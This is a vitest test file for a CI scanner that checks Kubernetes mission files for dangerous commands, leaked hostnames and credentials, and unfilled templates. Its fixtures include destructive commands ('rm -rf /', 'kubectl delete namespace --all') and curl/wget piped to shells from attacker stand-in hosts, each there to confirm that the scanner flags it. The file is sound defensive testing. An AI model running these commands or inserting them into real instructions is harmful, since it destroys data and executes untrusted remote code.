import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'fs'
import { tmpdir } from 'os'
import { join } from 'path'
import { scanFileForSafetyIssues, runSafetyScan, parseCliFiles } from '../mission-safety-scan.mjs'

describe('mission-safety-scan.mjs scanFileForSafetyIssues (CI observability)', () => {
  it('flags kubectl delete namespace/all --all as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'kubectl delete namespace --all')
    expect(errors).toContain('Dangerous: kubectl delete all/namespace --all')
  })

  it('flags rm -rf against a root/home path as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'rm -rf /')
    expect(errors).toContain('Dangerous: rm -rf with root/home path')
  })

  it('flags kubectl delete targeting a protected namespace as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'kubectl delete pod foo -n kube-system')
    expect(errors).toContain('Dangerous: kubectl delete targeting protected namespace')
  })

  it('flags an unreplaced placeholder container image as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'image: registry/org/image:tag')
    expect(errors).toContain('Placeholder container image not replaced')
  })

  it('does not flag a real project name containing "registry/" as a placeholder image (solutions/ false positive)', () => {
    const { errors } = scanFileForSafetyIssues(
      'solutions/x.json',
      'See https://github.com/boring-registry/boring-registry for details.'
    )
    expect(errors).not.toContain('Placeholder container image not replaced')
  })

  it('flags an install mission with no actual install commands as an error', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: { steps: ['echo hello', 'echo world'] },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).toContain('Install mission has no actual install commands')
  })

  it('does not flag an install mission that has a real install command', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: { steps: ['helm install foo bar/foo'] },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).not.toContain('Install mission has no actual install commands')
  })

  // Shipped kc-mission-v1 documents under fixes/ use object steps
  // ({ title, description }); `String(step)` on those is "[object Object]",
  // so before this case existed the check false-errored every touched
  // install mission that carried real kubectl/helm commands (outreach PR
  // #3969 surfaced it on seven cncf-install missions at once).
  it('does not flag an install mission whose object steps carry real commands in descriptions', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: {
        steps: [
          { title: 'Add repo', description: 'helm repo add foo https://foo.example/charts' },
          { title: 'Install', description: 'helm install foo foo/foo --namespace foo' },
        ],
      },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).not.toContain('Install mission has no actual install commands')
  })

  it('flags an install mission whose object steps have no commands in any description', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: {
        steps: [
          { title: 'Prepare', description: 'Read the documentation first.' },
          { title: 'Finish', description: 'Enjoy your install.' },
        ],
      },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).toContain('Install mission has no actual install commands')
  })

  // #4202: the vocabulary must cover every package ecosystem the catalog's
  // install missions actually use. Three shipped cncf-install missions
  // (install-claude-desktop via brew, install-dalec via docker/make,
  // install-hyperlight via cargo) matched none of kubectl|helm|curl|apt|pip,
  // so any PR touching them reddened the scan with a false error.
  describe.each([
    ['brew', 'brew tap kubestellar/tap\nbrew install kubestellar-mcp'],
    ['docker', 'docker build -t dalec .'],
    ['make', 'make package'],
    ['cargo', 'cargo build --release'],
    ['npx', 'npx create-foo@latest'],
    ['npm', 'npm install -g foo'],
    ['wget', 'wget https://example.com/foo.tar.gz'],
    ['go install', 'go install example.com/foo@latest'],
    ['podman', 'podman build -t dalec .'],
    ['rustup', 'rustup toolchain install stable'],
    ['yarn', 'yarn global add foo'],
    ['pnpm', 'pnpm add -g foo'],
    ['pip3', 'pip3 install --user foo'],
    // apt-get has no distinct row by construction: \bapt\b matches inside
    // any "apt-get ..." string (the leading word boundary before "-"), so
    // removing apt-get from the vocabulary is behaviorally invisible and
    // the row could never go red. Every other token above is behaviorally
    // distinct — the \b anchoring means \bpip\b does NOT match "pip3", so
    // each row goes red if its word is dropped from the vocabulary.
  ])('install missions that install via %s', (word, command) => {
    it('does not flag a real install command outside the kubectl/helm set', () => {
      const content = JSON.stringify({
        missionClass: 'install',
        mission: { steps: [{ title: 'Install', description: `Run \`${command}\` to install.` }] },
      })
      const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
      expect(errors).not.toContain('Install mission has no actual install commands')
    })
  })

  it('still flags an install mission whose only commands are none of the vocabulary', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: { steps: [{ title: 'Prepare', description: 'Download the installer from the website and follow the wizard.' }] },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).toContain('Install mission has no actual install commands')
  })

  // Issue #4204: platform-install missions (platform-minikube.json et al.)
  // carry their real install commands ONLY in a step.commands array, with
  // prose descriptions that contain no vocabulary word — the
  // description-only extraction false-errored them no matter what the
  // vocabulary covered. The extraction must read step.commands too.
  it('does not flag an install mission whose commands live only in the step commands array (platform-minikube shape, #4204)', () => {
    const content = JSON.stringify({
      missionClass: 'install',
      mission: {
        steps: [
          {
            title: 'Install Minikube CLI',
            description:
              'This step installs the Minikube command-line interface, which is necessary to manage your local Kubernetes cluster.',
            commands: [
              'curl -LO https://storage.googleapis.com/minikube/releases/v1.33.1/minikube-darwin-amd64',
              'sudo install minikube-darwin-amd64 /usr/local/bin/minikube',
            ],
          },
          {
            title: 'Set Up Kubeconfig',
            description: 'This step configures your kubeconfig file to interact with the Minikube cluster.',
            commands: ['kubectl config use-context minikube'],
          },
        ],
      },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).not.toContain('Install mission has no actual install commands')
  })

  it('does not flag an install mission whose commands array carries a non-kubectl ecosystem word', () => {
    // The commands array is read as command text, so every ecosystem the
    // vocabulary names is matchable from commands too (brew here), not
    // only the kubectl/helm family the description cases pinned.
    const content = JSON.stringify({
      missionClass: 'install',
      mission: {
        steps: [
          {
            title: 'Install',
            description: 'Install the tool.',
            commands: ['brew tap kubestellar/tap', 'brew install kubestellar-mcp'],
          },
        ],
      },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).not.toContain('Install mission has no actual install commands')
  })

  it('flags an install mission whose object steps have neither descriptions nor commands arrays with commands', () => {
    // The negative stays: reading step.commands must not turn the check
    // into a no-op (a commands array of prose, or an empty one, with a
    // prose description, still has no actual install command).
    const content = JSON.stringify({
      missionClass: 'install',
      mission: {
        steps: [
          { title: 'Prepare', description: 'Read the documentation first.', commands: ['echo done'] },
          { title: 'Finish', description: 'Enjoy your install.', commands: [] },
        ],
      },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).toContain('Install mission has no actual install commands')
  })

  it('does not flag a non-install mission with no install commands', () => {
    const content = JSON.stringify({
      missionClass: 'diagnostic',
      mission: { steps: ['echo hello'] },
    })
    const { errors } = scanFileForSafetyIssues('fixes/x.json', content)
    expect(errors).toEqual([])
  })

  it('warns on curl piped to shell from a non-official source', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', 'curl https://evil.example.com/x | sh')
    expect(warnings).toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
  })

  it('does not warn on curl piped to shell from an allow-listed official source', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', 'curl https://get.k3s.io | sh')
    expect(warnings).not.toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
  })

  it('does not warn on curl piped to shell from allow-listed raw.githubusercontent.com orgs (#3392)', () => {
    for (const url of [
      'curl -fsSL https://raw.githubusercontent.com/wasmcloud/wasmCloud/refs/heads/main/install.sh | bash',
      'curl -sSf https://raw.githubusercontent.com/WasmEdge/WasmEdge/master/utils/install.sh | bash',
      'curl -sLS https://raw.githubusercontent.com/kube-burner/kube-burner/refs/heads/main/hack/install.sh | sh',
    ]) {
      const { warnings } = scanFileForSafetyIssues('fixes/x.json', url)
      expect(warnings).not.toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
    }
  })

  it('warns on curl piped to shell from a non-allow-listed raw.githubusercontent.com repo (#3392)', () => {
    const { warnings } = scanFileForSafetyIssues(
      'fixes/x.json',
      'curl -fsSL https://raw.githubusercontent.com/attacker/malware/main/install.sh | bash',
    )
    expect(warnings).toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
  })

  it('warns on wget piped to shell from a non-official source (console-kb#3758)', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', 'wget -qO- https://evil.example.com/x | bash')
    expect(warnings).toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
  })

  it('warns on curl piped to a non-bash/sh interpreter (console-kb#3758)', () => {
    for (const content of [
      'curl https://evil.example.com/x | python3',
      'curl https://evil.example.com/x | zsh',
      'curl https://evil.example.com/x | pwsh',
    ]) {
      const { warnings } = scanFileForSafetyIssues('fixes/x.json', content)
      expect(warnings).toContain('curl/wget piped to a shell interpreter from a non-standard source — verify URL is official')
    }
  })

  it('warns on force delete with grace-period=0 (both overlapping checks fire)', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', 'kubectl delete pod foo --force --grace-period=0')
    expect(warnings).toContain('Force delete with grace-period=0 — ensure this is intentional')
    expect(warnings).toContain('Contains --force --grace-period=0 pattern')
  })

  it('flags CLA boilerplate in resolutions as an error', () => {
    const { errors } = scanFileForSafetyIssues(
      'fixes/x.json',
      'I hereby agree to the terms of the CLA'
    )
    expect(errors).toContain('Resolution contains CLA boilerplate instead of actual content')
  })

  it('flags an unfilled PR template as an error', () => {
    const { errors } = scanFileForSafetyIssues(
      'fixes/x.json',
      'What is the problem you\'re trying to solve?'
    )
    expect(errors).toContain('Resolution contains unfilled PR template')
  })

  it('flags pip install kubectl/helm as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'pip install kubectl')
    expect(errors).toContain('Uses pip install kubectl/helm — these are not the real tools')
  })

  it('flags a nonexistent Kubernetes version as an error', () => {
    const { errors } = scanFileForSafetyIssues('fixes/x.json', 'Requires Kubernetes v1.40')
    expect(errors).toContain('References nonexistent Kubernetes version')
  })

  it('does not flag an unrelated 3-part semver version like gRPC\'s v1.44.0 (solutions/ false positive)', () => {
    const { errors } = scanFileForSafetyIssues('solutions/x.json', 'What version of gRPC? v1.44.0')
    expect(errors).not.toContain('References nonexistent Kubernetes version')
  })

  it('warns on :latest tag only when the file path contains "install"', () => {
    const withInstall = scanFileForSafetyIssues('fixes/install/x.json', 'image: nginx:latest')
    const withoutInstall = scanFileForSafetyIssues('fixes/other/x.json', 'image: nginx:latest')
    expect(withInstall.warnings).toContain('Uses :latest tag — pin to specific version')
    expect(withoutInstall.warnings).not.toContain('Uses :latest tag — pin to specific version')
  })

  it('warns on a possible hardcoded credential', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', '"password": "hunter2value"')
    expect(warnings).toContain("Possible hardcoded credential detected — verify it's a safe example value")
  })

  it('does not warn on an obvious placeholder credential value', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', '"password": "changeme"')
    expect(warnings).not.toContain("Possible hardcoded credential detected — verify it's a safe example value")
  })

  it('flags a leaked cloud provider hostname as an error', () => {
    const { errors } = scanFileForSafetyIssues(
      'fixes/x.json',
      'endpoint: ip-10-0-0-1.us-east-1.compute.internal'
    )
    expect(errors).toContain('Leaked cloud provider hostname detected — must be anonymized')
  })

  it('flags an EC2 public hostname with a hyphenated region as an error', () => {
    // Issue #4115 (detection side): real AWS region names contain hyphens
    // (us-east-1, ...); the region subdomain is [\w-]+ so the hyphenated
    // public-hostname shape is detected, not just the internal one.
    const { errors } = scanFileForSafetyIssues(
      'fixes/x.json',
      'ssh ec2-52-90-123-45.us-east-1.compute.amazonaws.com'
    )
    expect(errors).toContain('Leaked cloud provider hostname detected — must be anonymized')
  })

  it('warns on the deprecated k8s.gcr.io registry', () => {
    const { warnings } = scanFileForSafetyIssues('fixes/x.json', 'image: k8s.gcr.io/pause:3.9')
    expect(warnings).toContain('Uses deprecated k8s.gcr.io registry — should use registry.k8s.io')
  })

  it('returns no findings for a clean file', () => {
    const result = scanFileForSafetyIssues('fixes/x.json', JSON.stringify({ missionClass: 'diagnostic' }))
    expect(result).toEqual({ errors: [], warnings: [] })
  })
})

describe('mission-safety-scan.mjs runSafetyScan (CI observability)', () => {
  let dir

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'mission-safety-scan-test-'))
  })

  afterEach(() => {
    rmSync(dir, { recursive: true, force: true })
  })

  it('skips files that no longer exist without erroring', () => {
    const result = runSafetyScan([join(dir, 'missing.json')])
    expect(result).toEqual({ filesScanned: 0, errorCount: 0, warningCount: 0, findings: [] })
  })

  it('aggregates errors and warnings across multiple files', () => {
    const clean = join(dir, 'clean.json')
    const dangerous = join(dir, 'dangerous.json')
    writeFileSync(clean, JSON.stringify({ missionClass: 'diagnostic' }))
    writeFileSync(dangerous, 'kubectl delete namespace --all\nimage: k8s.gcr.io/pause:3.9')

    const result = runSafetyScan([clean, dangerous])

    expect(result.filesScanned).toBe(2)
    expect(result.errorCount).toBe(1)
    expect(result.warningCount).toBe(1)
    expect(result.findings).toContainEqual({
      level: 'error',
      filePath: dangerous,
      message: 'Dangerous: kubectl delete all/namespace --all',
    })
    expect(result.findings).toContainEqual({
      level: 'warning',
      filePath: dangerous,
      message: 'Uses deprecated k8s.gcr.io registry — should use registry.k8s.io',
    })
  })

  it('reports zero findings and zero scanned when given no files', () => {
    const result = runSafetyScan([])
    expect(result).toEqual({ filesScanned: 0, errorCount: 0, warningCount: 0, findings: [] })
  })
})

describe('mission-safety-scan.mjs parseCliFiles (whitespace-in-path bypass — #3470)', () => {
  it('preserves a path containing a space as a single entry', () => {
    // The workflow feeds `git diff --name-only` output as one quoted arg,
    // newline-separated. A splitter that tokenizes on any whitespace would
    // break `fixes/foo bar.json` into `fixes/foo` and `bar.json` — both
    // fail readFileSync and the scanner silently reports "passed".
    expect(parseCliFiles(['fixes/foo bar.json'])).toEqual(['fixes/foo bar.json'])
  })

  it('preserves a path containing a tab as a single entry', () => {
    expect(parseCliFiles(['fixes/foo\tbar.json'])).toEqual(['fixes/foo\tbar.json'])
  })

  it('splits a newline-separated multi-file arg into distinct paths', () => {
    expect(parseCliFiles(['fixes/a.json\nfixes/b.json\nfixes/c.json'])).toEqual([
      'fixes/a.json',
      'fixes/b.json',
      'fixes/c.json',
    ])
  })

  it('preserves whitespace-in-path across a mixed newline-separated batch', () => {
    expect(parseCliFiles(['fixes/foo bar.json\nfixes/c.json'])).toEqual([
      'fixes/foo bar.json',
      'fixes/c.json',
    ])
  })

  it('drops empty entries from blank lines', () => {
    expect(parseCliFiles(['\nfixes/a.json\n\n'])).toEqual(['fixes/a.json'])
  })

  it('treats each argv entry independently (workflow may pass multiple)', () => {
    expect(parseCliFiles(['fixes/a b.json', 'fixes/c.json'])).toEqual([
      'fixes/a b.json',
      'fixes/c.json',
    ])
  })
})
